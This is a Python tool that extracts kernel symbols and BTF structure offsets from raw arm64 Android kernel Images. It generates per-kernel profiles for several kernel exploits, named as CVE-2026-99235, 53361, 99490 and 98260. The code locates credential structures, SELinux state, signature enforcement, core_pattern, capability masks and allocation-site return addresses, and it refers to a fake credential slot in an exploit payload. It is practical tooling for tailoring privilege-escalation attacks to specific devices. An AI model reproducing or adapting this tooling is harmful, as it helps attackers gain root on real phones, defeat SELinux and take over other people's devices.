#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
symtool.py - unified raw kernel Image symbol & profile generator for ExtractKit.

Given a decompressed raw arm64 Image, extract kallsyms and generate per-kernel
profiles/tables. A wrapped Android boot image must be unpacked first. 99235
requires a complete 35-key profile, with structures read from this kernel BTF:
  * 99235 full profile      (ek99235/profiles/ek99235-<token>.profile)
  * magic 8-key profile     (ksu61-other|tracefsraw/profiles/<release>.profile)
  * 53361 profile           (ek53361/profiles/ek53361-<token>.profile)
  * kaslr profile           (tracefsraw/kaslr/kaslr-<release>.profile)
  * 53361 ksyms table       (ek53361/ksyms/ek53361-<token>.ksyms)
  * ko_syms table           (ksu61-other/syms/ko_syms-<release>.txt)
  * wacom EK-W1 JSON        (wacom/profiles/<release>.json)  [needs a same-KMI template]
  * wacom ko-syms table     (wacom/ko-syms-<release>.txt)     [needs a same-KMI template]

Usage:
  symtool.py <Image> [-o OUTDIR] [--payload PAYLOAD_DIR] [--btf PATH]
             [--data symtool_data.json] [--kallsyms-out PATH]
             [--verify] [--no-wacom]

Only stdlib is required: kallsyms (legacy/modern) and BTF are parsed internally.
capstone is optional for cred_site_low21; dynamic BL anchors use the raw bytes.
"""
import struct, sys, re, argparse, json, os
from pathlib import Path

try:
    from capstone import Cs, CS_ARCH_ARM64, CS_MODE_ARM
    HAVE_CAPSTONE = True
except Exception:
    HAVE_CAPSTONE = False

IDENT = re.compile(r'^[A-Za-z_.\$][A-Za-z0-9_.\$]*$')
TT_PAT = re.compile(rb'(?:[\x21-\x7e]{1,40}\x00){256}')
IMG = None

def u16(o): return struct.unpack_from('<H', IMG, o)[0]
def u32(o): return struct.unpack_from('<I', IMG, o)[0]
def u64(o): return struct.unpack_from('<Q', IMG, o)[0]
def read_rec(q):
    ln = IMG[q]; q += 1
    if ln & 0x80:
        ln = (ln & 0x7f) | (IMG[q] << 7); q += 1
    return ln, q

def find_tt(b):
    global IMG; IMG = b
    for m in TT_PAT.finditer(b):
        t = m.start(); p = t
        for _ in range(256):
            q = b.find(b'\x00', p)
            if q < 0: break
            p = q + 1
        for pad in range(0, 16):
            ti = p + pad
            if ti + 512 > len(b): continue
            vals = [u16(ti + 2*i) for i in range(256)]
            if vals[0] == 0 and all(vals[i] < vals[i+1] for i in range(255)):
                toks = []
                for i in range(256):
                    s = t + vals[i]
                    e = t + vals[i+1] - 1 if i < 255 else b.find(b'\x00', s, s+64)
                    if s > e or e - s > 512: toks = None; break
                    toks.append(b[s:e])
                if toks: return t, ti, toks
    return None

def find_markers_runs(b):
    global IMG; IMG = b
    out = []; n = len(b); o = 0
    while o + 4 <= n:
        if b[o:o+4] == b'\x00\x00\x00\x00':
            prev = 0; run = 1; p = o + 4
            while p + 4 <= n and run < 4096:
                v = u32(p); d = v - prev
                if d <= 4 or d > 400000: break
                run += 1; prev = v; p += 4
            if run >= 128:
                out.append((o, run)); o = p; continue
        o += 4
    return out

def parse_symbols(b, verbose=True):
    """Return (symbols, base). symbols = list[(addr:int, typ:str, name:str)]."""
    global IMG; IMG = b
    modern = parse_modern_symbols(b, verbose)
    if modern is not None: return modern
    tt = find_tt(b)
    if not tt: raise RuntimeError('token_table not found')
    T, TI, toks = tt
    if verbose: print('[+] token_table@%#x index@%#x' % (T, TI))
    runs = find_markers_runs(b)
    if verbose: print('[+] markers candidates: %s' % [(hex(o), m) for o, m in runs])
    for MO, MC in runs:
        m1 = u32(MO + 4); hits = []; p = max(0, MO - 8*1024*1024)
        while p < MO:
            ln, q = read_rec(p)
            if 1 <= ln <= 64 and q + ln <= MO:
                raw = b''.join(toks[x] for x in b[q:q+ln])
                if len(raw) >= 2 and IDENT.match(raw[1:].decode('latin1')):
                    qq = p; ok = True
                    for _ in range(256):
                        l2, qq = read_rec(qq)
                        if not (1 <= l2 <= 512): ok = False; break
                        qq += l2
                    if ok and qq - p == m1: hits.append(p)
            p += 1
        if not hits: continue
        chosen = None
        for ns_try in hits:
            q = ns_try; cnt_try = 0; positions = []
            while q < MO - 4:
                st = q; ln, q = read_rec(q)
                if not (1 <= ln <= 512): break
                q += ln
                if cnt_try % 256 == 0: positions.append(st - ns_try)
                cnt_try += 1
            if positions[:MC] == [u32(MO + 4*i) for i in range(MC)]:
                chosen = (ns_try, cnt_try); break
        if not chosen: continue
        ns, cnt = chosen
        cands = []
        for o in range(max(0, ns - 0x2000), ns):
            v = u64(o)
            if 0xffffff8000000000 <= v < 0xffffffffffffffff and (v & 0xfff) == 0:
                cands.append((o - 4*cnt, o)); cands.append((o - 4*cnt - 4, o))
        def banner_check(offoff, base):
            qq = ns
            for i in range(cnt):
                ln, qq = read_rec(qq)
                raw = b''.join(toks[x] for x in b[qq:qq+ln]); qq += ln
                if raw[1:] == b'linux_banner':
                    o = u32(offoff + 4*i)
                    addr = base - (0x100000000 - o) if o >= 0x80000000 else base + o
                    for HEAD in HEADS:
                        r = addr - base + HEAD
                        if 0 <= r < len(b) - 16 and b[r:r+14] == b'Linux version ': return True
            return False
        picked = None
        for a, bo in cands:
            if a < 0 or a + 4*cnt + 8 > len(b): continue
            base = u64(bo)
            vals = [u32(a + 4*i) for i in range(min(4096, cnt))]
            run = [base - (0x100000000 - x) if x >= 0x80000000 else base + x for x in vals]
            mono = sum(1 for i in range(1, len(run)) if run[i] >= run[i-1])
            if mono < len(run) * 9 // 10: continue
            if banner_check(a, base): picked = (a, bo, base); break
        if not picked: continue
        offoff, bo, base = picked
        out = []; bad = 0; q = ns
        for i in range(cnt):
            ln, q = read_rec(q)
            raw = b''.join(toks[x] for x in b[q:q+ln]); q += ln
            o = u32(offoff + 4*i)
            addr = base - (0x100000000 - o) if o >= 0x80000000 else base + o
            typ = chr(raw[0]); name = raw[1:].decode('latin1')
            if not IDENT.match(name): bad += 1
            out.append((addr, typ, name))
        if verbose:
            mono = sum(1 for i in range(1, len(out)) if out[i][0] >= out[i-1][0])
            print('[+] markers@%#x(%d) names@%#x offsets@%#x base@%#x=%#x' % (MO, MC, ns, offoff, bo, base))
            print('[+] %d symbols, mono %d/%d, bad names %d' % (len(out), mono, len(out)-1, bad))
        return out, base
    raise RuntimeError('no valid layout')

def parse_modern_symbols(b, verbose=True):
    """Parse the 6.4+ layout: num_syms | names | markers | tokens | token_index | offsets | base.

    The legacy parser below assumes offsets/base precede names. New kernels
    (including the 6.12.58 g142 image) put the token table immediately after
    markers and offsets/base after token_index. Keep this path self-contained:
    every candidate is validated against the full marker table before returning.
    """
    def header(q):
        ln = b[q]; q += 1
        if ln & 0x80:
            ln = (ln & 0x7f) | (b[q] << 7); q += 1
        return ln, q

    def tokens_at(start):
        if start <= 0 or start >= len(b): return None
        toks = []; starts = []; p = start
        for _ in range(256):
            starts.append(p - start)
            q = b.find(b'\x00', p, min(p + 512, len(b)))
            if q < 0: return None
            tok = b[p:q]
            if any(x < 0x20 or x > 0x7e for x in tok): return None
            toks.append(tok); p = q + 1
        return toks, p, starts

    def token_index(table_end, starts):
        for delta in range(33):
            ti = table_end + delta
            if ti + 512 > len(b): continue
            vals = [b[ti + 2*i] | (b[ti + 2*i + 1] << 8) for i in range(256)]
            if vals[0] != 0 or any(vals[i] <= vals[i-1] or vals[i] > 8192 for i in range(1, 256)): continue
            if all(v == s for v, s in zip(vals, starts)): return ti
        return None

    def walk(start, markers_off, mcount):
        positions = []; q = start; count = 0
        while q < markers_off and q + 2 < len(b):
            st = q
            ln, q = header(q)
            if not (1 <= ln <= 512):
                if markers_off - q <= 8: break
                return -1, positions
            if count % 256 == 0 and count // 256 < mcount: positions.append(st - start)
            q += ln; count += 1
        return count, positions

    def names_start(toks, markers_off, markers):
        upper = markers_off - markers[-1]
        if upper <= 0 or upper > markers_off: return None
        for p in range(max(0, upper - 256 * 1024), markers_off):
            ln, q = header(p)
            if not (1 <= ln <= 64 and q + ln <= markers_off): continue
            raw = b''.join(toks[x] for x in b[q:q + ln])
            if len(raw) < 2 or not IDENT.match(raw[1:].decode('latin1')): continue
            qq = p; ok = True
            for _ in range(256):
                l2, qq2 = header(qq)
                if not (1 <= l2 <= 512): ok = False; break
                qq = qq2 + l2
            if not (ok and qq - p == markers[1]): continue
            count, positions = walk(p, markers_off, len(markers))
            if count > 0 and positions[:len(markers)] == markers: return p
        return None

    for markers_off, mcount in find_markers_runs(b):
        markers = [u32_at(b, markers_off + 4*i) for i in range(mcount)]
        table_off = (markers_off + 4*mcount + 7) & ~7
        parsed = tokens_at(table_off)
        if parsed is None: continue
        toks, table_end, starts = parsed
        ti = token_index(table_end, starts)
        if ti is None: continue
        offsets_off = (ti + 512 + 3) & ~3
        ns = names_start(toks, markers_off, markers)
        if ns is None: continue
        count, positions = walk(ns, markers_off, mcount)
        if count <= 0 or positions[:mcount] != markers: continue
        base_off = (offsets_off + 4*count + 7) & ~7
        if base_off + 8 > len(b): continue
        base = u64_at(b, base_off)
        if not (base >= 0xffffff8000000000 and base < (1 << 64) and base & 0xfff == 0): continue
        out = []; q = ns
        for i in range(count):
            ln, q2 = header(q)
            raw = b''.join(toks[x] for x in b[q2:q2 + ln])
            q = q2 + ln
            off = u32_at(b, offsets_off + 4*i)
            addr = base - (0x100000000 - off) if off >= 0x80000000 else base + off
            typ = chr(raw[0]); name = raw[1:].decode('latin1')
            if name: out.append((addr, typ, name))
        if not out: continue
        text = next((a for a, t, n in out if n in ('_text', '_stext')), None)
        if text is not None and not (text == base or 0 <= text - base <= 0x200000): continue
        if verbose:
            mono = sum(1 for i in range(1, len(out)) if out[i][0] >= out[i-1][0])
            print('[+] modern layout: markers@%#x(%d) names@%#x tokens@%#x index@%#x offsets@%#x base@%#x=%#x' %
                  (markers_off, mcount, ns, table_off, ti, offsets_off, base_off, base))
            print('[+] %d symbols, mono %d/%d' % (len(out), mono, max(0, len(out)-1)))
        return out, base
    return None

def u32_at(b, o): return struct.unpack_from('<I', b, o)[0]
def u64_at(b, o): return struct.unpack_from('<Q', b, o)[0]

def symmap(symbols):
    m = {}
    for a, t, n in symbols: m[n] = a
    return m

def token_of(release):
    m = re.search(r'g([0-9a-f]{12})', release)
    return m.group(1) if m else release.replace('.', '_')
def kmi3(release):
    return '-'.join(release.split('-')[:3])
def kmi_family(release):
    """Template key, e.g. 6.12.58-android16... -> 6.12 (kmi3 is for wacom releases)."""
    m = re.match(r'^(\d+\.\d+)\.', release)
    return m.group(1) if m else release.split('-')[0]
def hx(v): return '0x%x' % v

MAGIC_KEYS = [('trace_event_reg','trace_event_reg'),('global_trace','global_trace'),
             ('named_triggers','named_triggers'),('trigger_hist_cmd','trigger_hist_cmd'),
             ('init_task','init_task'),('ok_to_free_tracepoints','ok_to_free_tracepoints'),
             ('selinux_state','selinux_state'),('sig_enforce','sig_enforce')]

# 99235 v2 structural contract: (profile key, BTF struct, member).  Mirrors EkProfileForge.
FIELDS_99235 = [
    ('task_cred', 'task_struct', 'cred'), ('task_real_cred', 'task_struct', 'real_cred'),
    ('task_tasks', 'task_struct', 'tasks'), ('task_pid', 'task_struct', 'pid'),
    ('cred_security', 'cred', 'security'), ('cred_user', 'cred', 'user'),
    ('cred_user_ns', 'cred', 'user_ns'), ('cred_ucounts', 'cred', 'ucounts'),
    ('cred_group', 'cred', 'group_info'), ('cred_cap_inh', 'cred', 'cap_inheritable'),
    ('cred_cap_perm', 'cred', 'cap_permitted'), ('cred_cap_eff', 'cred', 'cap_effective'),
    ('cred_cap_bset', 'cred', 'cap_bset'), ('cred_cap_amb', 'cred', 'cap_ambient'),
    ('tef_call', 'trace_event_file', 'event_call'), ('tef_tr', 'trace_event_file', 'tr'),
    ('tef_triggers', 'trace_event_file', 'triggers'), ('evd_list', 'event_trigger_data', 'list'),
    ('evd_priv', 'event_trigger_data', 'private_data'), ('evd_cmdops', 'event_trigger_data', 'cmd_ops'),
    ('evd_named', 'event_trigger_data', 'named_list'), ('evd_name', 'event_trigger_data', 'name'),
    ('htd_file', 'hist_trigger_data', 'event_file'), ('tec_class', 'trace_event_call', 'class'),
    ('tclass_system', 'trace_event_class', 'system'),
    ('tef_flags', 'trace_event_file', 'flags'), ('tef_sm_ref', 'trace_event_file', 'sm_ref'),
    ('tef_tm_ref', 'trace_event_file', 'tm_ref'), ('tec_tp', 'trace_event_call', 'tp'),
    ('tec_flags', 'trace_event_call', 'flags'), ('tclass_probe', 'trace_event_class', 'probe'),
    ('tclass_reg', 'trace_event_class', 'reg'), ('tclass_fields', 'trace_event_class', 'fields'),
    ('fef_link', 'ftrace_event_field', 'link'), ('fef_name', 'ftrace_event_field', 'name'),
    ('fef_type', 'ftrace_event_field', 'type'), ('fef_filter_type', 'ftrace_event_field', 'filter_type'),
    ('fef_offset', 'ftrace_event_field', 'offset'), ('fef_size', 'ftrace_event_field', 'size'),
    ('fef_is_signed', 'ftrace_event_field', 'is_signed'),
    ('tp_name', 'tracepoint', 'name'), ('tp_static_call_key', 'tracepoint', 'static_call_key'),
    ('tp_iterator', 'tracepoint', 'iterator'), ('tp_funcs', 'tracepoint', 'funcs'),
    ('tpf_func', 'tracepoint_func', 'func'), ('tpf_data', 'tracepoint_func', 'data'),
    ('tpf_prio', 'tracepoint_func', 'prio'),
]
CRED_FIELDS_99235 = ['usage', 'uid', 'gid', 'suid', 'sgid', 'euid', 'egid', 'fsuid', 'fsgid']
# cred_off is the fake credential slot in this engine payload, NOT a kernel offset.
# tpf_stride is sizeof(tracepoint_func). fef_len is optional (absent on 5.15).
KEYS_99235_STRUCT = [x[0] for x in FIELDS_99235] + ['cred_' + m for m in CRED_FIELDS_99235] + ['tpf_stride', 'cred_off']

def parse_btf(data):
    """Parse a BTF blob; return named struct/union member byte offsets (no deps)."""
    if len(data) < 24: raise ValueError("BTF: truncated header")
    magic, ver, flags, hdr_len, type_off, type_len, str_off, str_len = struct.unpack_from("<HBBIIIII", data, 0)
    total = hdr_len + str_off + str_len
    if magic != 0xeb9f or ver != 1 or hdr_len != 24 or total > len(data): raise ValueError("BTF: bad header")
    if type_len == 0 or str_len == 0: raise ValueError("BTF: empty section")
    tbase, tend, sbase = hdr_len + type_off, hdr_len + type_off + type_len, hdr_len + str_off
    if tend > total or not (hdr_len <= tbase <= tend <= sbase): raise ValueError("BTF: overlapping sections")
    def text(off):
        if off < 0 or off >= str_len: raise ValueError("BTF: string offset out of bounds")
        end = data.find(b"\x00", sbase + off, sbase + str_len)
        if end < 0: raise ValueError("BTF: unterminated string")
        return data[sbase + off:end].decode("utf8", "replace")
    records, o = {}, tbase
    while o < tend:
        if o + 12 > tend: raise ValueError("BTF: truncated type")
        name_off, info, size = struct.unpack_from("<III", data, o)
        kind, vlen, kflag, nm, base = (info >> 24) & 31, info & 65535, info >> 31, text(name_off) if name_off else "", o + 12
        extra = {1: 4, 3: 12, 6: 8, 13: 8, 14: 4, 15: 12, 17: 4, 19: 12}.get(kind, 0)
        if kind in (4, 5):
            if base + vlen * 12 > tend: raise ValueError("BTF: truncated aggregate")
            members = {}
            for i in range(vlen):
                mo, mt, mb = struct.unpack_from("<III", data, base + i * 12)
                mname = text(mo) if mo else ""
                if kflag:
                    bitoff, bits = mb & 0xffffff, mb >> 24
                else:
                    bitoff, bits = mb, 0
                members.setdefault(mname, (bitoff >> 3, bits))
            records.setdefault(nm, []).append((kind, members))
        elif kind in (1, 14, 17): extra = 4
        elif kind == 15: extra = vlen * 12
        elif kind == 3: extra = 12
        elif kind == 6: extra = vlen * 8
        elif kind == 13: extra = vlen * 8
        elif kind == 19: extra = vlen * 12
        elif kind not in (0, 2, 7, 8, 9, 10, 11, 12, 16, 18): raise ValueError("BTF: unknown kind %d" % kind)
        o = base + extra
    if o != tend: raise ValueError("BTF: type section length mismatch")
    return records

def _parse_btf_flat(data):
    """Parse BTF type records with member type ids and bitfields for anonymous flattening."""
    if len(data) < 24: raise ValueError("BTF: truncated header")
    magic, ver, flags, hdr_len, type_off, type_len, str_off, str_len = struct.unpack_from("<HBBIIIII", data, 0)
    total = hdr_len + str_off + str_len
    if magic != 0xeb9f or ver != 1 or hdr_len != 24 or total > len(data): raise ValueError("BTF: bad header")
    if type_len == 0 or str_len == 0: raise ValueError("BTF: empty section")
    tbase, tend, sbase = hdr_len + type_off, hdr_len + type_off + type_len, hdr_len + str_off
    if tend > total or not (hdr_len <= tbase <= tend <= sbase): raise ValueError("BTF: overlapping sections")
    def text(off):
        if off < 0 or off >= str_len: raise ValueError("BTF: string offset out of bounds")
        end = data.find(b"\x00", sbase + off, sbase + str_len)
        if end < 0: raise ValueError("BTF: unterminated string")
        return data[sbase + off:end].decode("utf8", "replace")
    records, o = [None], tbase
    while o < tend:
        if o + 12 > tend: raise ValueError("BTF: truncated type")
        name_off, info, size = struct.unpack_from("<III", data, o)
        kind, vlen, kflag = (info >> 24) & 31, info & 65535, (info >> 31) & 1
        nm, base = text(name_off) if name_off else "", o + 12
        members = []
        if kind in (4, 5):
            if base + vlen * 12 > tend: raise ValueError("BTF: truncated aggregate")
            for i in range(vlen):
                mo, mt, mb = struct.unpack_from("<III", data, base + i * 12)
                bitoff, bits = (mb & 0xffffff, mb >> 24) if kflag else (mb, 0)
                members.append((text(mo) if mo else "", mt, bitoff, bits))
            extra = vlen * 12
        elif kind in (1, 14, 17): extra = 4
        elif kind == 3: extra = 12
        elif kind in (6, 13): extra = vlen * 8
        elif kind == 15: extra = vlen * 12
        elif kind == 19: extra = vlen * 12
        elif kind in (0, 2, 7, 8, 9, 10, 11, 12, 16, 18): extra = 0
        else: raise ValueError("BTF: unknown kind %d" % kind)
        if base + extra > tend: raise ValueError("BTF: truncated type payload")
        records.append({"kind": kind, "name": nm, "size": size, "members": members,
                        "type_id": size if kind in (8, 9, 10, 11, 18) else None})
        o = base + extra
    if o != tend: raise ValueError("BTF: type section length mismatch")
    return records

def _flat_btf(records, tid, base=0, stack=()):
    """Return named members with byte offsets inside anonymous struct/union aggregates."""
    seen = set()
    while True:
        if not isinstance(tid, int) or tid <= 0 or tid >= len(records): raise ValueError("BTF: invalid type id")
        if tid in seen: raise ValueError("BTF: cyclic type modifiers")
        seen.add(tid)
        rec = records[tid]
        if rec["kind"] not in (8, 9, 10, 11, 18): break
        tid = rec["type_id"]
    if rec["kind"] not in (4, 5): return {}
    if tid in stack or len(stack) >= 8: raise ValueError("BTF: cyclic or too deeply nested aggregate")
    out = {}
    for name, mt, bitoff, bits in rec["members"]:
        byte = base + (bitoff >> 3)
        if name:
            if name in out and out[name] != (byte, bits): raise ValueError("BTF: duplicate flattened member " + name)
            out[name] = (byte, bits)
        else:
            for k, v in _flat_btf(records, mt, byte, stack + (tid,)).items():
                if k in out and out[k] != v: raise ValueError("BTF: duplicate flattened member " + k)
                out[k] = v
    return out

def layout99235_from_btf(data):
    """Resolve the 99235 contract from actual BTF members, not named-member-only records."""
    recs = _parse_btf_flat(data)
    groups, out, missing = {}, {}, []
    def group(st):
        if st in groups: return groups[st]
        candidates = [(i, r) for i, r in enumerate(recs) if r and r["kind"] in (4, 5) and r["name"] == st]
        if not candidates:
            groups[st] = None; return None
        canonical = candidates[0][1]
        flat = _flat_btf(recs, candidates[0][0])
        for i, r in candidates[1:]:
            if r["kind"] != canonical["kind"] or r["size"] != canonical["size"] or _flat_btf(recs, i) != flat:
                raise ValueError("BTF: ambiguous duplicate struct " + st)
        groups[st] = flat; return flat
    for key, st, member in FIELDS_99235:
        flat = group(st)
        vals = flat.get(member) if flat is not None else None
        if vals is None:
            missing.append(st + "." + member); continue
        byte, bits = vals
        # is_signed is a one-bit field on some 6.6/6.12 builds; the payload writes its byte word.
        if bits != 0 and key != "fef_is_signed":
            missing.append(st + "." + member + "(bitfield)"); continue
        out[key] = hx(byte)
    cred = group("cred")
    for member in CRED_FIELDS_99235:
        key = "cred_" + member
        vals = cred.get(member) if cred is not None else None
        if vals is None or vals[1] != 0:
            missing.append("cred." + member + ("(bitfield)" if vals is not None else "")); continue
        out[key] = hx(vals[0])
    tpfunc = next((r for r in recs if r and r["kind"] == 4 and r["name"] == "tracepoint_func"), None)
    if tpfunc is None or tpfunc["size"] <= 0:
        missing.append("tracepoint_func.size")
    else:
        out["tpf_stride"] = hx(tpfunc["size"])
    fef = group("ftrace_event_field")
    if fef is not None and "len" in fef:
        if fef["len"][1] != 0: missing.append("ftrace_event_field.len(bitfield)")
        else: out["fef_len"] = hx(fef["len"][0])
    out["cred_off"] = "0x400"
    return out, missing

def btf99235_from_image(b, verbose=True):
    """Find a complete, self-consistent BTF blob in a raw decompressed kernel image."""
    pos, seen = 0, 0
    while True:
        pos = b.find(b"\x9f\xeb\x01\x00", pos)
        if pos < 0: return None
        seen += 1
        if pos + 24 <= len(b):
            magic, ver, flags, hdr_len, to, tl, so, sl = struct.unpack_from("<HBBIIIII", b, pos)
            total = hdr_len + so + sl
            if magic == 0xeb9f and ver == 1 and hdr_len == 24 and tl >= 10000 and sl >= 1000 and to + tl <= so and pos + total <= len(b):
                try:
                    out, missing = layout99235_from_btf(b[pos:pos + total])
                    allowed = set(KEYS_99235_STRUCT) | {"fef_len"}
                    if not missing and set(KEYS_99235_STRUCT) <= set(out) and set(out) <= allowed:
                        if verbose: print("[+] BTF @%#x: 57 required structure values%s + cred slot" % (pos, " + optional fef_len" if "fef_len" in out else ""))
                        return out
                except ValueError as e:
                    if verbose: print("[.] BTF candidate @%#x rejected: %s" % (pos, e))
        pos += 1
        if seen > 4096: return None
ANCHORS = [('worker_cfi_link','uhid_device_add_worker',0),('selinux_link','selinux_state',0),
           ('cred_alloc_link','prepare_creds',0x20),('skbdata_link','sock_alloc_send_pskb',0x78),
           ('target_link','core_pattern',0xf4)]
ALLOC_SYMS = ['kmem_cache_alloc','kmem_cache_alloc_noprof','kmem_cache_zalloc',
              'kmem_cache_alloc_trace','kmem_cache_alloc_trace_noprof','__kmem_cache_alloc_node']
SKB_ALLOC_SYMS = ['alloc_skb_with_frags','__alloc_skb','alloc_skb']
HEADS = (0, 0x1000, 0x2000, 0x3000, 0x4000, 0x8000)

def ram_head(b, base, va):
    """Find the file HEAD such that va maps to a raw 'Linux version ' banner."""
    for HEAD in (0, 0x1000, 0x2000, 0x3000, 0x4000, 0x8000):
        r = va - base + HEAD
        if 0 <= r < len(b) - 16 and b[r:r+14] == b'Linux version ': return HEAD
    return None

def u32va(b, base, head, va):
    off = va - base + head
    if off < 0 or off + 4 > len(b): return None
    return struct.unpack_from('<I', b, off)[0]

def cred_site_low21(b, base, head, K):
    """First BL from prepare_creds|prepare_kernel_cred to a kmem_cache_alloc family target."""
    alloc = {K[n] for n in ALLOC_SYMS if n in K}
    if not alloc: return 0
    for fn in ('prepare_creds', 'prepare_kernel_cred'):
        va = K.get(fn)
        if not va: continue
        for pc in range(va, va + 0x4000, 4):
            w = u32va(b, base, head, pc)
            if w is None: break
            if (w & 0xFC000000) != 0x94000000: continue
            imm = w & 0x03FFFFFF
            if imm & 0x02000000: imm -= 0x04000000
            tgt = pc + (imm << 2)
            if tgt in alloc: return (pc + 4) & 0x1FFFFF
    return 0

def _try_blret(b, base, head, fnva, targets, limit=0x4000):
    """First BL in fn whose branch target is in targets -> pc+4 retaddr."""
    if not fnva or not targets: return None
    for pc in range(fnva, fnva + limit, 4):
        w = u32va(b, base, head, pc)
        if w is None: break
        if (w & 0xFC000000) != 0x94000000: continue
        imm = w & 0x03FFFFFF
        if imm & 0x02000000: imm -= 0x04000000
        tgt = pc + (imm << 2)
        if tgt in targets: return pc + 4
    return None

def bl_retaddr(b, base, fnva, targets):
    """HEAD-agnostic BL return-address resolver (image offset 0x1000 etc)."""
    for H in HEADS:
        r = _try_blret(b, base, H, fnva, targets)
        if r is not None: return r
    return None

def cap_from_image(b, base, head, K):
    va = K.get('cap_last_cap')
    if not va: return None, None
    w = u32va(b, base, head, va)
    if w is None: return None, None
    n = w & 0xFFFFFFFF
    return n, (1 << (n + 1)) - 1

def gen_magic(release, token, K):
    lines = ['# CVE-2026-99235 profile | per-kernel generated for ' + release,
             'release=' + release, 'token=' + token]
    miss = []
    for key, sym in MAGIC_KEYS:
        v = K.get(sym)
        if v is None: miss.append(sym); continue
        lines.append('%s=%s' % (key, hx(v)))
    return '\n'.join(lines) + '\n', miss

def gen_99235(release, token, K, layout):
    """Full required profile; fef_len is emitted only when the kernel BTF exposes it."""
    lines = ['# CVE-2026-99235 link + structure profile', '# generated from %s kallsyms + local BTF' % token,
             'release=' + release, 'token=g' + token]
    miss = []
    for key, sym in MAGIC_KEYS:
        if key == 'sig_enforce': continue
        v = K.get(sym)
        if v is None: miss.append(sym); continue
        lines.append('%s=%s' % (key, hx(v)))
    for key in KEYS_99235_STRUCT:
        v = (layout or {}).get(key)
        if not isinstance(v, str) or not re.fullmatch(r"0x[0-9a-f]+", v):
            miss.append(key + "(BTF)"); continue
        lines.append('%s=%s' % (key, v.lower()))
    if layout is not None and "fef_len" in layout:
        v = layout["fef_len"]
        if not isinstance(v, str) or not re.fullmatch(r"0x[0-9a-f]+", v):
            miss.append("fef_len(BTF)")
        else:
            lines.append('fef_len=' + v.lower())
    if miss: return '\n'.join(lines) + '\n', miss
    return '\n'.join(lines) + '\n', []

def gen_53361(release, token, K, tmpl_keys, cred_site=0, dyn_anchor=None, ref_struct=None):
    """Strictly follow template key order; replace only the 5 kallsyms anchors + sig_enforce."""
    anchor_syms = {k: (s, a) for k, s, a in ANCHORS}
    dyn = dyn_anchor or {}
    lines = ['# 53361 per-kernel profile (%s)' % token,
             '# symtool.py generated from %s kallsyms + same-KMI structural template' % release,
             'release=' + release, 'token=g' + token]
    miss = []
    for key, tval in tmpl_keys.items():
        if key in ('release', 'token'): continue
        if key in dyn:
            v = dyn[key]
            if v is None: miss.append(key + '(dyn)'); continue
            val = hx(v)
        elif key in anchor_syms:
            sym, add = anchor_syms[key]
            v = K.get(sym)
            if v is None: miss.append(sym); continue
            val = hx(v + add)
        elif key == 'sig_enforce_link':
            v = K.get('sig_enforce')
            if v is None: miss.append('sig_enforce'); continue
            val = hx(v)
        else:
            # structural offsets: prefer per-token reference profile
            # (historical calibration batches differ by cred_*_off), else KMI template.
            val = ref_struct.get(key, tval) if ref_struct else tval
        lines.append('%s=%s' % (key, val))
    return '\n'.join(lines) + '\n', miss

def gen_ksyms(release, K, whitelist):
    names = sorted(n for n in whitelist if n in K)
    lines = ['# release=%s names=%d/%d' % (release, len(names), len(whitelist)),
             '# names=%d/%d' % (len(names), len(whitelist))]
    lines += ['%s %s' % (n, hx(K[n])) for n in names]
    return '\n'.join(lines) + '\n', len(names), len(whitelist)

def gen_ko_syms(K, whitelist):
    names = sorted(n for n in whitelist if n in K)
    return '\n'.join('%s %s' % (n, hx(K[n])) for n in names) + '\n', len(names), len(whitelist)

WACOM_SYMS = {
  'sym_uhid_worker':['uhid_device_add_worker','uhid_add_worker'],
  'sym_inject_event':['input_inject_event'], 'sym_selinux_state':['selinux_state'],
  'sym_init_cred':['init_cred'], 'sym_per_cpu_offset':['__per_cpu_offset'],
  'sym_runqueues':['runqueues'], 'sym_input_dev_list':['input_dev_list'],
}

def gen_wacom(release, K, tmpl, cred_site, cap_last, cap_mask):
    """Copy a same-KMI wacom template, overwrite the per-kernel fields."""
    w = dict(tmpl)
    w['release'] = release
    w['label'] = 'in-app ' + release
    for key, cands in WACOM_SYMS.items():
        for c in cands:
            if c in K: w[key] = hx(K[c]); break
    w['cred_site_low21'] = cred_site
    if cap_last is not None: w['cap_last_cap'] = cap_last
    if cap_mask is not None: w['cap_full_mask'] = cap_mask
    return w

def gen_wacom_ko_syms(release, K, names):
    have = sorted(n for n in names if n in K)
    lines = ['# format: 1', '# kernel_release: ' + release, '# symbol_count: %d' % len(have)]
    lines += ['%s %s' % (n, hx(K[n])) for n in have]
    return '\n'.join(lines) + '\n', len(have)

# ---- CVE-2026-99490 / 98260 (M6+Forge)：与 App 内融合的 M6Calib 同一份契约 ----
# 99490 是 17 键扁平 profile：符号型键取本机 kallsyms，复合站点同 KMI 内固定
# （继承随包模板），两个 *_site_low21 从镜像反汇编 BL 返址现算 —— 和 53361 的
# cred_site 同源，绝不写死别的 build 的低 21 位。
M6_99490_KEYS = [
    'release', 'hid_sites', 'wacom_sites', 'data_sites', 'uhid_hid_driver',
    'uhid_hid_start', 'skb_site', 'hid_open_report', 'wacom_hid_str',
    'uhid_raw_request', 'selinux_state', 'wacom_udev_list_lock',
    'cred_site_low21', 'worker_link', 'wacom_driver', 'selinux_avc',
    'avc_node_site_low21',
]
M6_99490_SYMS = {
    'uhid_hid_driver': 'uhid_hid_driver',
    'uhid_hid_start': 'uhid_hid_start',
    'uhid_raw_request': 'uhid_raw_request',
    'hid_open_report': 'hid_open_report',
    'selinux_state': 'selinux_state',
    'wacom_udev_list_lock': 'wacom_udev_list_lock',
    'wacom_driver': 'wacom_driver',
    'worker_link': 'uhid_device_add_worker',
}
# 复合站点：随包裁剪符号表里没有它们，同 KMI build 间固定，继承模板。
M6_99490_TEMPLATE_KEYS = [
    'hid_sites', 'wacom_sites', 'data_sites', 'skb_site', 'wacom_hid_str', 'selinux_avc',
]
AVC_ALLOC_FNS = ['avc_node_alloc', 'avc_alloc_node', 'avc_insert', 'avc_node_insert']
M6_98260_RELEASES = ['6.1.157-android14-11-g84ffa64b710b', '6.1.157-android14-11-g7db56fb8f741']

def parse_kv(text):
    # Parse a key=value profile into a dict (comments/blank lines dropped).
    out = {}
    for ln in text.splitlines():
        if ln and not ln.startswith('#') and '=' in ln:
            k, v = ln.split('=', 1); out[k.strip()] = v.strip()
    return out

def avc_node_site_low21(b, base, head, K):
    targets = {K[n] for n in ALLOC_SYMS if n in K}
    if not targets: return 0
    for fn in AVC_ALLOC_FNS:
        va = K.get(fn)
        if not va: continue
        r = _try_blret(b, base, head, va, targets)
        if r is not None: return r & 0x1FFFFF
    return 0

